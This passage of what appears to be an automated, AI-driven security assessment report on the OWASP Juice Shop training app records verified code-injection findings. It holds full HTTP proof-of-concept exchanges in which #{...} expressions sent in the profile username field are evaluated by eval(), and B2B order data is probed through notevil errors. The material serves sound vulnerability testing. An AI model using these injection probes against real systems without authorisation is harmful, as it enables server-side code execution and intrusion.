⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 51** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{6184*5279}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfc2a477f7⟧&username=⟦%23%7B6184%2A5279%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5109 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5108 → 5109 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦32645336⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 53** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{6184+5279}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfc2a477f7⟧&username=⟦%23%7B6184%2B5279%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5106 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5108 → 5106 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11463⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{6184*5280}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfc2a477f7⟧&username=⟦%23%7B6184%2A5280%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5109 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5108 → 5109 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦32651520⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{6184+5280}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfc2a477f7⟧&username=⟦%23%7B6184%2B5280%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5106 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5108 → 5106 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11464⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5108 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5109 B · 200, 5106 B

the agent said: "Setting username to a #{...} expression via POST /profile causes eval() server-side; GET /profile then renders the evaluated arithmetic result instead of the literal text, proving server-side code execution."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-008-5117ad971d4ab2ce-exchanges.json`, `evidence/T-008-5117ad971d4ab2ce-poc.har`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png` · [test details](#details-t-008)

<a id="t-050"></a>
#### 🟥 T-050 · Stored username evaluated with eval in profile page — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-94 · injection | not-reviewed | 2026-12-21 18:38 UTC | [F-050](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-050) |

**What the test showed:** Code injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 39, 49: 302; baseline input, read with /profile, steps 40, 50: 200; true condition, steps 41, 45, 51, 55: 302, the same answer; true condition, read with /profile, steps 42, 46, 52, 56: its result returned; false condition, steps 43, 47, 53, 57: 302, the same answer; false condition, read with /profile, steps 44, 48, 54, 58: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5128 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5126 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5128 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5126 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5131 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5129 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 500, 1044 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png)

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png)

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-explanation-1.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 47, 48, 51, 52, 53, 54, 55, 56, 57, 58.

```text
Test agent's account: Setting username to #{'vrf612d5ade:'+(1969*2090)} via POST /profile, then GET /profile, rendered 'vrf612d5ade:4115210' — the computed product, not the literal text — proving the stored value is passed to eval() server-side. Repeats with other expressions and plain baselines reproduced the pattern.
```

**Normal request · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to a plain marker string (baseline)
```

```http
POST /profile HTTP/1.1

{"username":"vrf612d5ade-plain"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 40** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Read profile with plain baseline username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{'vrf612d5ade:'+(1969*2090)}
⟦"username":"#{'vrf612d5ade:'+(1969*2090)}"⟧: The injected expression sent in the username field
```

```http
POST /profile HTTP/1.1

{⟦"username":"#{'vrf612d5ade:'+(1969*2090)}"⟧}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 42** · `GET /profile` as account-1 → 200, 5137 bytes

```text
Test agent: Profile page shows the computed product, not the literal expression
Verifier's observation: its result returned
⟦vrf612d5ade:4115210⟧: Returned computed product, proving server-side evaluation
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrf612d5ade:4115210⟧
```

**Control · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to the false-pair expression #{'vrf612d5ade:'+(1969+2090)}
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrf612d5ade:'+(1969+2090)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 44** · `GET /profile` as account-1 → 200, 5134 bytes

```text
Test agent: Profile page shows the sum, confirming expression evaluation changes with input
Verifier's observation: its result returned
⟦vrf612d5ade:4059⟧: Changing to a sum changed the output, ruling out a fixed value
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrf612d5ade:4059⟧
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second true-pair expression #{'vrf612d5ade:'+(1969*2091)}
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrf612d5ade:'+(1969*2091)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5137 bytes

```text
Test agent: Profile page shows the second product, repeating the effect
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

vrf612d5ade:4117179
```

**Normal request · step 49** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat baseline plain username
```

```http
POST /profile HTTP/1.1

{"username":"vrf612d5ade-plain"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 50** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Profile page back to plain, unevaluated marker
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 47** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrf612d5ade:'⟦+(1969+2091)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 48** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf612d5ade:⟦4060⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 51** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrf612d5ade:'⟦+(1969*2090)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5124 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf612d5ade:⟦4115210⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 53** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrf612d5ade:'⟦+(1969+2090)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf612d5ade:⟦4059⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrf612d5ade:'⟦+(1969*2091)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5124 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf612d5ade:⟦4117179⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrf612d5ade:'⟦+(1969+2091)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf612d5ade:⟦4060⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5124 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5137 B · 200, 5134 B

the agent said: "Stored username wrapped as #{...} is passed to eval() in GET /profile; setting username to #{'vrf612d5ade:'+({{expression}})} via POST /profile should cause GET /profile to render the computed arithmetic result with the marker, proving server-side code execution."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-050-exchanges.json`, `evidence/T-050-poc.har`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-explanation-1.png` · [test details](#details-t-050)

<a id="t-049"></a>
#### 🟥 T-049 · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 Verified without exploit, medium confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-21 18:40 UTC | [F-049](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-049) |

**What the test showed:** Code injection through orderLinesData, because only names no code can know make the backend fail when sent in orderLinesData.

- ✓ **Why this proves it:** Only the fresh names, which no code can know, raised an error; names the language always knows did not, and an input that is only looked up treats all of them alike. So the backend evaluates the input as code. No exploit ran, so this shows the weakness without confirming it.
- ✓ **All steps:** known name 'undefined', steps 35, 39: evaluated without error; known name 'Number', steps 37, 41: evaluated without error; unknown name, steps 34, 36, 38, 40: evaluation failed.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 19 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png)

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-049-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Sending an undefined bare identifier in orderLinesData triggers a server-side notevil evaluation error (500, notevil stack trace), while the same position with a known JS global name evaluates without error (200), confirming orderLinesData is executed as code server-side. No computed result was returned and no sandbox bypass/RCE was shown.
```

**Attack · step 34** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Unknown identifier causes notevil evaluation error
Verifier's observation: evaluation failed
⟦/juice-shop/node_modules/notevil/index.js:380⟧: notevil evaluation stack trace, proving code is executed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(vrfbe5e17bc86)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>⟦/juice-shop/node_modules/notevil/index.js:380⟧</title>
```

**Control · step 35** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Known global name evaluates without error
Verifier's observation: evaluated without error
⟦"cid":"vrf4c487fff"⟧: finding marker echoed back on successful evaluation
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{⟦"cid":"vrf4c487fff"⟧,"orderNo":"2ce625b49520697cc4db1cc11230d5b2","paymentDue":"2027-01-04T18:40:11.242Z"}
```

**Attack · step 36** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Second unknown identifier also errors
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(vrfa9ec4d4ce1)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 37** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Second known global name evaluates without error
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrf4c487fff","orderNo":"2ce625b49520697cc4db1cc11230d5b2","paymentDue":"2027-01-04T18:40:11.642Z"}
```

**Control · step 38** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat: unknown identifier errors again
Verifier's observation: evaluation failed
```

```http
